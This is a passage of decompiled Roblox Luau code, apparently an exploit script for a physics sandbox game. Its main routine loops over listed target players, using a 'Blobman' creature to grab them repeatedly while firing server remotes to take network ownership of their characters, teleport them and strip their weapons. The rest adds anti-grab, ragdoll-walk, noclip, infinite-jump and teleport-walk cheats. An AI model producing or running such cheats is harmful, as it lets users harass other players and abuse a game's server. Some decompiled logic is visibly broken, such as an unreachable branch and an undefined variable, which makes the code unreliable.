			if v404 then
				Humanoid.BreakJointsOnDeath = false
			end

			if v394:FindFirstChildOfClass("BallSocketConstraint") then
				v394.BallSocketConstraint.Attachment0 = nil
			end

			local FallenPartsDestroyHeight = workspace.FallenPartsDestroyHeight
			local v406 = FallenPartsDestroyHeight <= -50000 and -49999 or (FallenPartsDestroyHeight <= -100 and -99 or -100)
			local Torso = v392:FindFirstChild("Torso")

			if Torso then
				Torso.CFrame = CFrame.new(Torso.Position.X, v406, Torso.Position.Z)
			end
		end

		if not CFrame_ then
			return true
		end

		t2.value74(CFrame_)

		return true
	end

	task.spawn(function()
		while t2.value70 do
			for _, v in ipairs(t2.value69) do
				local v410 = game.Players:FindFirstChild(v)
				local v411

				if v410 then
					v411 = not table.find(t2.value67, v410.Name)
				else
					v411 = v410
				end

				if v411 then
					local value65 = not t2.value66:FindFirstChild(v) and t2.value65

					if value65 then
						value65 = t2.value65:FindFirstChild(v)
					end

					if not value65 then
						local Character = v410.Character

						if Character then
							Character = Character:FindFirstChildOfClass("Humanoid")
						end

						if Character then
							Character = Character.Health > 0
						end

						if Character then
							if not t20[v410] then
								t20[v410] = true
								task.spawn(function()
									if not v391(v410) then
										t20[v410] = nil

										return
									end

									task.wait(2)
									t20[v410] = nil
								end)
							end
						else
							t20[v410] = nil
						end
					end
				elseif v410 then
					t20[v410] = nil
				end
			end

			task.wait(0.05)
		end
	end)
end

t2.value77 = t1.value1
blobLoopT4 = false

function BlobRelease(p35, p36, p37)
	args = { p35:FindFirstChild(p37 .. "Detector"):FindFirstChild(p37 .. "Weld"), p36 }

	local CreatureRelease = p35.BlobmanSeatAndOwnerScript.CreatureRelease
	local t21 = {}
	local args_ = args

	__set_list(t21, 1, {unpack(args_)})
	CreatureRelease:FireServer(unpack_(t21))
end
function BlobGrab(p38, p39, p40)
	args = { p38:FindFirstChild(p40 .. "Detector"), p39, p38:FindFirstChild(p40 .. "Detector"):FindFirstChild(p40 .. "Weld") }

	local CreatureGrab = p38.BlobmanSeatAndOwnerScript.CreatureGrab
	local args_ = args

	CreatureGrab:FireServer(unpack(args_))
end
function t2.value73(p41)
	local Character = p41.Character
	local Torso = Character:FindFirstChild("Torso")
	local Character2 = t2.value63.Character

	if Character2 then
		Character2 = Character2:FindFirstChild("HumanoidRootPart")
	end

	local networkPing, v423

	if Character then
	elseif Character then
		networkPing = game:GetService("Players").LocalPlayer:GetNetworkPing()
		v423 = Torso.Position + Torso.Velocity * (networkPing + 0.15)
		Character2.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
		Character2.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
		Character2.CFrame = CFrame.new(v423) * Torso.CFrame.Rotation
		Character2.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
		Character2.AssemblyAngularVelocity = Vector3.new(0, 0, 0)

		return true
	else
		return false
	end

	Character = Torso and Character2

	if Character then
		networkPing = game:GetService("Players").LocalPlayer:GetNetworkPing()
		v423 = Torso.Position + Torso.Velocity * (networkPing + 0.15)
		Character2.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
		Character2.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
		Character2.CFrame = CFrame.new(v423) * Torso.CFrame.Rotation
		Character2.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
		Character2.AssemblyAngularVelocity = Vector3.new(0, 0, 0)

		return true
	else
		return false
	end
end
function t2.value74(p42)
	local Character = t2.value63.Character

	if Character then
		Character = t2.value63.Character:FindFirstChild("HumanoidRootPart")
	end

	if not Character then
		return
	end

	local HumanoidRootPart = t2.value63.Character.HumanoidRootPart

	HumanoidRootPart.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
	HumanoidRootPart.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
	HumanoidRootPart.CFrame = p42
	HumanoidRootPart.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
	HumanoidRootPart.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
end

t2.value78 = game:GetService("RunService")
OwnerKickMODED = false
SitMODED = false
OnlyOwner = false
SkipOL = false
OLTPValue = Vector3.new(0, 20, 0)

function loopPlayerBlobF4()
	t2.value72()

	local t22 = {
		value1 = {},
		value2 = {},
		value3 = {},
		value4 = {},
		value5 = {},
		value6 = {}
	}

	function t22.value7(p43)
		if not p43 then
			return
		end

		while true do
			if not blobLoopT4 then
				return
			end

			if not p43.Parent then
				break
			end

			local Character = p43.Character
			local v428 = Character

			while blobLoopT4 and not Character or not Character:FindFirstChild("Humanoid") do
				if not p43.Parent then
					return
				end

				task.wait(0.5)
				Character = p43.Character
				v428 = Character
			end

			local Humanoid

			if Character then
				Humanoid = Character:FindFirstChild("Humanoid")
			end

			if Humanoid then
				if not t22.value6[p43] then
					local Character2 = t2.value63.Character

					if Character2 then
						Character2 = Character2:FindFirstChild("HumanoidRootPart")
					end

					if Character2 then
						t22.value6[p43] = Character2.CFrame
					end
				end

				while true do
					local blobLoopT4_ = blobLoopT4 and Humanoid

					if blobLoopT4_ then
						blobLoopT4_ = Humanoid.Health <= 0
					end

					if not blobLoopT4_ then
						break
					end

					if not p43.Parent then
						return
					end

					if t22.value5[p43] then
						t22.value5[p43]:Destroy()
						t22.value5[p43] = nil
					end

					local Character2 = t2.value63.Character

					if Character2 then
						Character2 = Character2:FindFirstChild("HumanoidRootPart")
					end

					local v433

					if Character2 then
						v433 = t22.value6[p43]
					else
						v433 = Character2
					end

					if v433 then
						Character2.CFrame = t22.value6[p43]
					end

					if t22.value3[p43] then
						t22.value3[p43]:Disconnect()
						t22.value3[p43] = nil
					end

					if t22.value4[p43] then
						task.cancel(t22.value4[p43])
						t22.value4[p43] = nil
					end

					task.wait(0.5)
					Character = p43.Character

					if Character then
						Humanoid = Character:FindFirstChild("Humanoid")
					end
				end

				local _, v435, v436 = t2.value75(p43)

				if v435 and v436 then
					local Character2 = t2.value63.Character

					if Character2 then
						Character2 = Character2:FindFirstChild("HumanoidRootPart")
					end

					if Character2 then
						local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
						local v439 = Character.FindFirstChild(Character, "Torso")

						if HumanoidRootPart then
							local v440 = true
							local u441 = nil

							task.spawn(function()
								while true do
									local blobLoopT4_ = v440

									if blobLoopT4_ then
										blobLoopT4_ = blobLoopT4
									end

									if not (blobLoopT4_ and p43.Parent) then
										return
									end

									local v443, v444 = t2.value73(p43)

									if v443 and v444 then
										u441 = v444
									end

									task.wait()
								end
							end)

							local v445 = u441
							local v446 = false

							while blobLoopT4 do
								if not Character.Parent or (not Humanoid or Humanoid.Health <= 0) then
									v440 = false
									v446 = true

									local Character3 = t2.value63.Character

									if Character3 then
										Character3 = Character3:FindFirstChild("HumanoidRootPart")
									end

									if Character3 then
										local v448 = t22.value6[p43]
									end

									if v468 then
										Character3.CFrame = t22.value6[p43]
									end

									break
								end

								local Humanoid2 = t2.value63.Character and t2.value63.Character:FindFirstChildOfClass("Humanoid")

								if Humanoid2 then
									Humanoid2 = t2.value63.Character:FindFirstChildOfClass("Humanoid").SeatPart
								end

								local Parent

								if Humanoid2 then
									Parent = Humanoid2.Parent

									if Parent then
										Parent = Humanoid2.Parent.Name == "CreatureBlobman"
									end
								else
									Parent = Humanoid2
								end

								if Parent then
									t2.value64.GrabEvents.SetNetworkOwner:FireServer(v436, v436.CFrame)

									local PartOwner = v436:FindFirstChild("PartOwner")
									local isStringValue = PartOwner and PartOwner:IsA("StringValue")

									if isStringValue then
										isStringValue = PartOwner.Value == t2.value63.Name
									end

									if isStringValue then
										break
									end

									if currentBlobS then
										BlobGrab(currentBlobS, HumanoidRootPart, "Right")
										BlobRelease(currentBlobS, HumanoidRootPart, "Right")
									end

									if Humanoid then
										Humanoid.Sit = true
										task.wait(0.05)
										Humanoid.Sit = false
									end
								end

								task.wait(0.05)
							end

							if not v446 then
								v440 = false

								if Character2 then
									Character2.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
									Character2.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
								end

								if v445 then
									t2.value74(v445)
								elseif t22.value6[p43] then
									local _ = t22.value6[p43]

									t2.value74(t22.value6[p43])
								end

								if t22.value4[p43] then
									task.cancel(t22.value4[p43])
									t22.value4[p43] = nil
								end

								if not t22.value5[p43] then
									local StringValue = Instance.new("StringValue")

									StringValue.Name = "OwnerKickRagdoll"
									StringValue.Parent = v436
									t22.value5[p43] = StringValue
								end

								local v455, v456, v457 = ipairs(workspace:GetChildren())
								local t23 = {
									"NinjaKunai",
									"NinjaShuriken",
									"NinjaKatana",
									"ToolCleaver",
									"ToolDiggingForkRusty",
									"ToolPencil",
									"ToolPickaxe"
								}

								while true do
									local v459

									v457, v459 = v455(v456, v457)

									if not v457 then
										break
									end

									local isFolder = v459:IsA("Folder")

									if isFolder then
										local Name = v459.Name

										isFolder = Name.match(Name, "SpawnedInToys$")
									end

									if isFolder then
										for _, child in ipairs(v459.GetChildren(v459)) do
											local StickyPart = table.find(t23, child.Name)

											if StickyPart then
												StickyPart = child:FindFirstChild("StickyPart")
											end

											if StickyPart then
												local StickyPart2 = child.StickyPart
												local StickyWeld = StickyPart2:FindFirstChild("StickyWeld")
												local Part1 = StickyWeld and (StickyWeld:IsA("WeldConstraint") and StickyWeld.Part1)

												if Part1 then
													Part1 = StickyWeld.Part1:IsDescendantOf(Character)
												end

												if Part1 then
													t2.value64.GrabEvents.SetNetworkOwner:FireServer(StickyPart2, StickyPart2.CFrame)
													StickyPart2.CFrame = CFrame.new(0, 9999, 0)
												end
											end
										end
									end
								end

								if t22.value3[p43] then
									t22.value3[p43]:Disconnect()
									t22.value3[p43] = nil
								end

								local n1 = 0

								t22.value3[p43] = t2.value78.Heartbeat:Connect(function()
									if not blobLoopT4 or (not Character or (not Character.Parent or (not HumanoidRootPart or (not (HumanoidRootPart.Parent and Humanoid) or Humanoid.Health <= 0)))) then
										if t22.value3[p43] then
											local v469 = p43

											t22.value3[v469]:Disconnect()
											t22.value3[p43] = nil
											destroyCounts[p43] = nil
										end

										if t22.value4[p43] then
											task.cancel(t22.value4[p43])
											t22.value4[p43] = nil
										end

										if t22.value5[p43] then
											local v470 = p43

											t22.value5[v470]:Destroy()
											t22.value5[p43] = nil
										end

										if v439 then
											v439.Anchored = false
										end

										local Character3 = t2.value63.Character

										if Character3 then
											Character3 = Character3:FindFirstChild("HumanoidRootPart")
										end

										local v472

										if Character3 then
											v472 = t22.value6[p43]
										else
											v472 = Character3
										end

										if not v472 then
											return
										end

										Character3.CFrame = t22.value6[p43]
									else
										local Humanoid2 = t2.value63.Character and t2.value63.Character:FindFirstChildOfClass("Humanoid")

										if Humanoid2 then
											Humanoid2 = t2.value63.Character:FindFirstChildOfClass("Humanoid").SeatPart
										end

										local Parent = Humanoid2 and Humanoid2.Parent

										if Parent then
											Parent = Humanoid2.Parent.Name == "CreatureBlobman"
										end

										if not Parent then
											return
										end

										local v475 = HumanoidRootPart
										local v476 = Character2.CFrame * CFrame.new(OLTPValue)
										local v477 = (v475.Position - v476.Position).Magnitude > 5

										if v477 then
											v477 = tick() - n1 > 0.5
										end

										if v477 then
											n1 = tick()

											local CFrame_ = Character2.CFrame

											Character2.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
											Character2.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
											Character2.CFrame = HumanoidRootPart.CFrame
											t2.value64.GrabEvents.SetNetworkOwner:FireServer(HumanoidRootPart, HumanoidRootPart.CFrame)
											Character2.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
											Character2.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
											Character2.CFrame = CFrame_
											Character2.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
											Character2.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
										end

										t2.value64.GrabEvents.SetNetworkOwner:FireServer(HumanoidRootPart, unpack_({ CFrame.lookAt(Character2.Position, HumanoidRootPart.Position) }))

										if not OnlyOwner then
											t2.value64.GrabEvents.DestroyGrabLine:FireServer(HumanoidRootPart)
										end

										if SitMODED then
											Humanoid.Sit = true
										end

										local cFrame

										if blobLoopT4 then
											cFrame = Character2.CFrame * CFrame.new(OLTPValue)
										else
											cFrame = nil
										end

										if not cFrame then
											return
										end

										HumanoidRootPart.CFrame = cFrame
									end
								end)

								if SkipOL then
									task.wait(2)
								end

								t22.value4[p43] = task.spawn(function()
									while true do
										local blobLoopT4_ = blobLoopT4

										if blobLoopT4_ then
											blobLoopT4_ = Character

											if blobLoopT4_ then
												blobLoopT4_ = Character.Parent

												if blobLoopT4_ then
													blobLoopT4_ = HumanoidRootPart

													if blobLoopT4_ then
														blobLoopT4_ = HumanoidRootPart.Parent and Humanoid

														if blobLoopT4_ then
															blobLoopT4_ = Humanoid.Health > 0
														end
													end
												end
											end
										end

										if not blobLoopT4_ then
											return
										end

										local SkipOL_ = v439

										if SkipOL_ then
											SkipOL_ = SkipOL
										end

										if SkipOL_ then
											v439.Anchored = false
										end

										task.wait()
									end
								end)

								while blobLoopT4 do
									if not Character.Parent or (not HumanoidRootPart.Parent or Humanoid.Health <= 0) then
										if t22.value3[p43] then
											t22.value3[p43]:Disconnect()
											t22.value3[p43] = nil
										end

										if t22.value4[p43] then
											task.cancel(t22.value4[p43])
											t22.value4[p43] = nil
										end

										if t22.value5[p43] then
											t22.value5[p43]:Destroy()
											t22.value5[p43] = nil
										end

										if v439 then
											v439.Anchored = false
										end

										local Character3 = t2.value63.Character

										if Character3 then
											Character3 = Character3:FindFirstChild("HumanoidRootPart")
										end

										local v483

										if Character3 then
											v483 = t22.value6[p43]
										else
											v483 = Character3
										end

										if v483 then
											Character3.CFrame = t22.value6[p43]
										end

										break
									end

									local Humanoid2 = t2.value63.Character and t2.value63.Character:FindFirstChildOfClass("Humanoid")

									if Humanoid2 then
										Humanoid2 = t2.value63.Character:FindFirstChildOfClass("Humanoid").SeatPart
									end

									local Parent

									if Humanoid2 then
										Parent = Humanoid2.Parent

										if Parent then
											Parent = Humanoid2.Parent.Name == "CreatureBlobman"
										end
									else
										Parent = Humanoid2
									end

									if Parent then
										for _ = 1, 3 do
											if not blobLoopT4 or Humanoid.Health <= 0 then
												break
											end

											BlobGrab(currentBlobS, HumanoidRootPart, "Right")
											BlobRelease(currentBlobS, HumanoidRootPart, "Right")
											Humanoid.Sit = true
											task.delay(0.015, function()
												if not Humanoid then
													return
												end

												Humanoid.Sit = false
											end)
											t2.value78.Heartbeat:Wait()
										end
									else
										task.wait(0.01)
									end
								end

								if t22.value3[p43] then
									t22.value3[p43]:Disconnect()
									t22.value3[p43] = nil
								end

								if t22.value4[p43] then
									task.cancel(t22.value4[p43])
									t22.value4[p43] = nil
								end

								if t22.value5[p43] then
									t22.value5[p43]:Destroy()
									t22.value5[p43] = nil
								end

								if v439 then
									v439.Anchored = false
								end

								local Character3 = t2.value63.Character

								if Character3 then
									Character3 = Character3:FindFirstChild("HumanoidRootPart")
								end

								local v488

								if Character3 then
									v488 = t22.value6[p43]
								else
									v488 = Character3
								end

								if v488 then
									Character3.CFrame = t22.value6[p43]
								end
							end

							if t22.value6[p43] then
								t22.value6[p43] = nil
							end

							task.wait(0.5)
						else
							task.wait(0.5)
						end
					else
						task.wait(0.5)
					end
				else
					task.wait(0.5)
				end
			else
				task.wait(0.5)
			end
		end

		t22.value2[p43] = nil
		t22.value3[p43] = nil

		if t22.value4[p43] then
			task.cancel(t22.value4[p43])
			t22.value4[p43] = nil
		end

		if t22.value5[p43] then
			t22.value5[p43]:Destroy()
			t22.value5[p43] = nil
		end

		if t22.value6[p43] then
			t22.value6[p43] = nil
		end

		if not p43.Character then
			return
		end

		p43.Character:FindFirstChild("HumanoidRootPart")

		if not charTOR then
			return
		end

		charTOR.Anchored = false
	end

	task.spawn(function()
		while blobLoopT4 do
			local t24 = {}

			if t2.value68 then
				for _, v in pairs(t2.value68) do
					table.insert(t24, v)
				end
			end

			if t2.value69 then
				for _, v in pairs(t2.value69) do
					table.insert(t24, v)
				end
			end

			local v494, v495, v496 = ipairs(t24)

			while true do
				local v497

				v496, v497 = v494(v495, v496)

				if not v496 then
					break
				end

				local v498 = game.Players:FindFirstChild(v497)

				if v498 and v498 ~= t2.value63 and not (t2.value66:FindFirstChild(v497) or t2.value65:FindFirstChild(v497) or t22.value2[v498]) then
					t22.value2[v498] = true

					if not t22.value1[v498] then
						t22.value1[v498] = task.spawn(function()
							local function v499()
								t22.value7(v498)
							end

							pcall(v499)
							t22.value1[v498] = nil
							t22.value2[v498] = nil

							if t22.value3[v498] then
								local v500 = v498

								t22.value3[v500]:Disconnect()
								t22.value3[v498] = nil
							end

							if t22.value4[v498] then
								task.cancel(t22.value4[v498])
								t22.value4[v498] = nil
							end

							if t22.value5[v498] then
								local v501 = v498

								t22.value5[v501]:Destroy()
								t22.value5[v498] = nil
							end

							if t22.value6[v498] then
								t22.value6[v498] = nil
							end

							destroyCounts[v498] = nil

							if not v498.Character then
								return
							end

							v498.Character:FindFirstChild("HumanoidRootPart")

							if not charTOR then
								return
							end

							charTOR.Anchored = false
						end)
					end
				end
			end

			for k, v in pairs(t22.value1) do
				if not k.Parent then
					task.cancel(v)
					t22.value1[k] = nil
					t22.value2[k] = nil

					if t22.value3[k] then
						t22.value3[k]:Disconnect()
						t22.value3[k] = nil
					end

					if t22.value4[k] then
						task.cancel(t22.value4[k])
						t22.value4[k] = nil
					end

					if t22.value5[k] then
						t22.value5[k]:Destroy()
						t22.value5[k] = nil
					end

					if t22.value6[k] then
						t22.value6[k] = nil
					end

					destroyCounts[k] = nil

					if k.Character then
						k.Character:FindFirstChild("HumanoidRootPart")

						if charTOR then
							charTOR.Anchored = false
						end
					end
				end
			end

			task.wait(0.5)
		end

		local v504, v505, v506 = pairs(t22.value4)

		while true do
			local v507

			v506, v507 = v504(v505, v506)

			if not v506 then
				break
			end

			if v507 then
				v507:cancel()
			end
		end

		local v508, v509, v510 = pairs(t22.value1)

		while true do
			local v511

			v510, v511 = v508(v509, v510)

			if not v510 then
				break
			end

			task.cancel(v511)
		end

		local v512, v513, v514 = pairs(t22.value3)

		while true do
			local v515

			v514, v515 = v512(v513, v514)

			if not v514 then
				break
			end

			if v515 then
				v515:Disconnect()
			end
		end

		for _, v in pairs(t22.value5) do
			if v then
				v:Destroy()
			end
		end

		t22.value5 = {}

		local v518, v519, v520 = pairs(t22.value6)

		while true do
			local v521

			v520, v521 = v518(v519, v520)

			if not v520 then
				break
			end

			local Character = t2.value63.Character

			if Character then
				Character = Character:FindFirstChild("HumanoidRootPart")
			end

			if Character and v521 then
				Character.CFrame = v521
			end
		end

		t22.value6 = {}

		for _, player in ipairs(game.Players:GetPlayers()) do
			if player.Character then
				player.Character:FindFirstChild("HumanoidRootPart")

				if charTOR then
					charTOR.Anchored = false
				end
			end
		end

		t22.value1 = {}
		t22.value2 = {}
		t22.value3 = {}
		t22.value4 = {}
		destroyCounts = {}
	end)
end

masslessT = false
AntiBlobT = false

function masslessF()
	function applyMassless(p44)
		hrp = p44:WaitForChild("HumanoidRootPart")
		hum = p44:WaitForChild("Humanoid")

		if not masslessT then
			return
		end

		task.spawn(function()
			while true do
				local masslessT_ = masslessT

				if masslessT_ then
					masslessT_ = p44.Parent
				end

				if not masslessT_ then
					return
				end

				local v526 = p44

				for _, child in ipairs(v526.GetChildren(v526)) do
					if child:IsA("BasePart") then
						child.Massless = false
					end
				end

				task.wait()
			end
		end)
	end

	if t2.value63.Character then
		applyMassless(t2.value63.Character)
	end

	t2.value63.CharacterAdded:Connect(function(character)
		task.wait(1)
		applyMassless(character)
	end)
end

t2.value79 = {}
t2.value80 = nil

function AntiBlobF()
	if t2.value80 then
		t2.value80:Disconnect()
		t2.value80 = nil
	end

	t2.value80 = t2.value78.Stepped:Connect(function()
		if not AntiBlobT then
			if not t2.value80 then
				return
			end

			t2.value80:Disconnect()
			t2.value80 = nil

			return
		end

		local Character = t2.value63.Character

		if not Character then
			return
		end

		Character:FindFirstChild("Humanoid")

		local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
		local RootAttachment

		if HumanoidRootPart then
			RootAttachment = HumanoidRootPart:FindFirstChild("RootAttachment")
		else
			RootAttachment = HumanoidRootPart
		end

		if not (HumanoidRootPart and RootAttachment) then
			return
		end

		if t2.value65 then
			local ipairs_ = ipairs
			local value65 = t2.value65

			for _, child in ipairs_(value65.GetChildren(value65)) do
				if child.Name == "CreatureBlobman" then
					local s4 = "{me}"
					local VehicleSeat = child:FindFirstChild("VehicleSeat")
					local Occupant

					if VehicleSeat then
						Occupant = VehicleSeat.Occupant
					else
						Occupant = VehicleSeat
					end

					if Occupant then
						local Parent = VehicleSeat.Occupant.Parent

						if Parent then
							local playerFromCharacter = game.Players:GetPlayerFromCharacter(Parent)

							if playerFromCharacter then
								s4 = playerFromCharacter.Name
							end
						end
					end

					CheckBlob(child, HumanoidRootPart, RootAttachment, s4)
				end
			end
		end

		local v541, v542, v543 = ipairs(game.Players:GetPlayers())

		while true do
			local v544

			v543, v544 = v541(v542, v543)

			if not v543 then
				break
			end

			if v544 ~= t2.value63 then
				local v545 = workspace:FindFirstChild(v544.Name .. "SpawnedInToys")

				if v545 then
					local GetChildren = v545.GetChildren

					for _, v in ipairs(GetChildren(v545)) do
						if v.Name == "CreatureBlobman" then
							local Name = v544.Name
							local VehicleSeat = v:FindFirstChild("VehicleSeat")
							local Occupant

							if VehicleSeat then
								Occupant = VehicleSeat.Occupant
							else
								Occupant = VehicleSeat
							end

							if Occupant then
								local Parent = VehicleSeat.Occupant.Parent

								if Parent then
									local playerFromCharacter = game.Players:GetPlayerFromCharacter(Parent)

									if playerFromCharacter then
										Name = playerFromCharacter.Name
									end
								end
							end

							CheckBlob(v, HumanoidRootPart, RootAttachment, Name)
						end
					end
				end
			end
		end

		local PlotItems = workspace:FindFirstChild("PlotItems")

		if not PlotItems then
			return
		end

		for i = 1, 5 do
			local v556 = PlotItems:FindFirstChild("Plot" .. i)
			local v557

			if v556 then
				v557 = i

				for _, child in ipairs(v556.GetChildren(v556)) do
					if child.Name == "CreatureBlobman" then
						local v560 = "Plot " .. i
						local VehicleSeat = child:FindFirstChild("VehicleSeat")
						local Occupant

						if VehicleSeat then
							Occupant = VehicleSeat.Occupant
						else
							Occupant = VehicleSeat
						end

						if Occupant then
							local Parent = VehicleSeat.Occupant.Parent

							if Parent then
								local playerFromCharacter = game.Players:GetPlayerFromCharacter(Parent)

								if playerFromCharacter then
									v560 = playerFromCharacter.Name
								end
							end
						end

						CheckBlob(child, HumanoidRootPart, RootAttachment, v560)
					end
				end
			else
				v557 = i
			end
		end
	end)
end
function CheckBlob(p45, p46, p47, p48)
	if not p45:FindFirstChild("BlobmanSeatAndOwnerScript") then
		return
	end

	for _, v in ipairs({ "Left", "Right" }) do
		local v567 = p45:FindFirstChild(v .. "Detector")

		if v567 then
			local v568 = v567:FindFirstChild(v .. "Weld")
			local v569 = v567:FindFirstChild(v .. "AlignOrientation")
			local isAlignPosition = v568 and v568:IsA("AlignPosition")

			if isAlignPosition then
				isAlignPosition = v568.Attachment0 == p47
			end

			if isAlignPosition then
				local v571 = p48 .. " → " .. v .. " Grab"
				local now = tick()

				if not t2.value79[v571] or now - t2.value79[v571] >= 2 then
					t2.value79[v571] = now
					t2.value1:Notify({
						Title = "[ ✊ ]",
						Description = v571,
						Time = 3
					})
				end

				local function v573()
					t2.value64.CharacterEvents.RagdollRemote:FireServer(p46, 0)

					local Character = t2.value63.Character

					if not Character then
						return
					end

					local Head = Character:FindFirstChild("Head")
					local LeftArm = Character:FindFirstChild("Left Arm")
					local RightArm = Character:FindFirstChild("Right Arm")
					local LeftLeg = Character:FindFirstChild("Left Leg")
					local RightLeg = Character:FindFirstChild("Right Leg")

					if humanoid then
						humanoid.PlatformStand = true
					end

					local t25 = {}

					if p46 then
						local v581 = p46

						table.insert(t25, v581)
					end

					if Head then
						table.insert(t25, Head)
					end

					if LeftArm then
						table.insert(t25, LeftArm)
					end

					if RightArm then
						table.insert(t25, RightArm)
					end

					if LeftLeg then
						table.insert(t25, LeftLeg)
					end

					if RightLeg then
						table.insert(t25, RightLeg)
					end

					local v582, v583, v584 = ipairs(t25)

					while true do
						local v585

						v584, v585 = v582(v583, v584)

						if not v584 then
							break
						end

						v585.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
						v585.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
					end

					v569.Attachment0 = nil
					v568.Attachment0 = nil
					v568.Enabled = false
					v569.Enabled = false

					local v586, v587, v588 = ipairs(t25)

					while true do
						local v589

						v588, v589 = v586(v587, v588)

						if not v588 then
							break
						end

						v589.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
						v589.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
					end

					v568.Enabled = true
					v569.Enabled = true

					if not humanoid then
						for _, v2 in ipairs(t25) do
							v2.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
							v2.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
						end

						return
					end

					humanoid.PlatformStand = false

					for _, v2 in ipairs(t25) do
						v2.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
						v2.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
					end
				end

				local ok2, checkBlob = pcall(v573)

				if not ok2 then
					warn("CheckBlob: " .. checkBlob)
				end
			end
		end
	end
end

t2.value81 = false

function t2.value50(p49)
	local Character = t2.value63.Character
	local HumanoidRootPart

	if Character then
		HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
	else
		HumanoidRootPart = Character
	end

	if not (Character and HumanoidRootPart) then
		return
	end

	local CharacterEvents = t2.value64:FindFirstChild("CharacterEvents")

	if CharacterEvents then
		CharacterEvents = t2.value64.CharacterEvents:FindFirstChild("RagdollRemote")
	end

	if not CharacterEvents then
		return
	end

	CharacterEvents:FireServer(HumanoidRootPart, p49 and 1 or 0)
end
function startRagdollWalk()
	task.spawn(function()
		while t2.value81 do
			t2.value50(true)
			task.wait(0.001)
		end

		t2.value50(false)
	end)
	task.spawn(function()
		local v599 = false

		while t2.value81 do
			local Character = t2.value63.Character
			local Humanoid

			if Character then
				Humanoid = Character:FindFirstChild("Humanoid")
			else
				Humanoid = Character
			end

			local Torso

			if Character then
				Torso = Character:FindFirstChild("Torso")
			else
				Torso = Character
			end

			local LeftArm

			if Character then
				LeftArm = Character:FindFirstChild("Left Arm")
			else
				LeftArm = Character
			end

			local LeftLeg

			if Character then
				LeftLeg = Character:FindFirstChild("Left Leg")
			else
				LeftLeg = Character
			end

			if Character then
				Character = Character:FindFirstChild("Right Leg")
			end

			local Ragdolled

			if Humanoid then
				Ragdolled = Humanoid:FindFirstChild("Ragdolled")
			else
				Ragdolled = Humanoid
			end

			if LeftArm then
				LeftArm = LeftArm:FindFirstChild("RagdollLimbPart")
			end

			local isBasePart = LeftArm and LeftArm:IsA("BasePart")

			if isBasePart then
				isBasePart = LeftArm.CanCollide
			end

			if isBasePart then
				if Humanoid then
					Humanoid.AutoRotate = true
				end

				for _, v in ipairs({ LeftLeg, Character }) do
					if v then
						local RagdollLimbPart = v:FindFirstChild("RagdollLimbPart")
					end

					if v then
						v.CanCollide = false
					end
				end

				if Ragdolled then
					Ragdolled.Value = false
				end

				if not v599 then
					local u610 = true

					coroutine.wrap(function()
						while true do
							local value81 = t2.value81

							if value81 then
								value81 = LeftArm.CanCollide
							end

							if not value81 then
								u610 = false

								return
							end

							local v612, v613, v614 = ipairs({
								"Left Hip",
								"Left Shoulder",
								"Neck",
								"Right Hip",
								"Right Shoulder"
							})

							while true do
								local v615

								v614, v615 = v612(v613, v614)

								if not v614 then
									break
								end

								local v616 = Torso

								if v616 then
									v616 = Torso:FindFirstChild(v615)
								end

								if v616 then
									v616.Enabled = false
								end
							end

							task.wait(0.05)

							for _, v in ipairs({
								"Left Hip",
								"Left Shoulder",
								"Neck",
								"Right Hip",
								"Right Shoulder"
							}) do
								local v619 = Torso

								if v619 then
									v619 = Torso:FindFirstChild(v)
								end

								if v619 then
									v619.Enabled = true
								end
							end

							task.wait(0.05)
						end
					end)()
					v599 = u610
				end
			end

			task.wait(0.001)
		end

		local Character = t2.value63.Character

		if Character then
			Character = Character:FindFirstChild("Torso")
		end

		if not Character then
			return
		end

		for _, v in ipairs({
			"Left Hip",
			"Left Shoulder",
			"Neck",
			"Right Hip",
			"Right Shoulder"
		}) do
			local v623 = Character:FindFirstChild(v)

			if v623 then
				v623.Enabled = true
			end
		end
	end)
end

t2.value4.JumpRequest:Connect(function()
	local InfiniteJump = t2.value8.InfiniteJump

	if InfiniteJump then
		InfiniteJump = t2.value8.InfiniteJump.Value
	end

	if not InfiniteJump then
		return
	end

	local Character = t2.value6.Character
	local Humanoid = Character and Character:FindFirstChildOfClass("Humanoid")

	if not Humanoid then
		return
	end

	Humanoid:ChangeState("Jumping")
end)

local Stepped = t2.value78.Stepped

function t1.value1()
	local Value = t2.value8.Noclip and t2.value8.Noclip.Value

	if Value then
		Value = t2.value6.Character
	end

	if Value then
		local pairs_ = pairs
		local Character = t2.value6.Character

		for _, descendant in pairs_(Character.GetDescendants(Character)) do
			if descendant:IsA("BasePart") then
				descendant.CanCollide = false
			end
		end
	end

	local TPWalk = t2.value8.TPWalk

	if TPWalk then
		TPWalk = t2.value8.TPWalk.Value and t2.value6.Character

		if TPWalk then
			TPWalk = t2.value6.Character:FindFirstChild("HumanoidRootPart")
		end
	end

	if not TPWalk then
		return
	end

	local Humanoid = t2.value6.Character:FindFirstChildOfClass("Humanoid")
	local HumanoidRootPart = t2.value6.Character.HumanoidRootPart
	local v636

	if Humanoid then
		v636 = Humanoid.MoveDirection.Magnitude > 0
	else
		v636 = Humanoid
	end

	if not v636 then
		return
	end

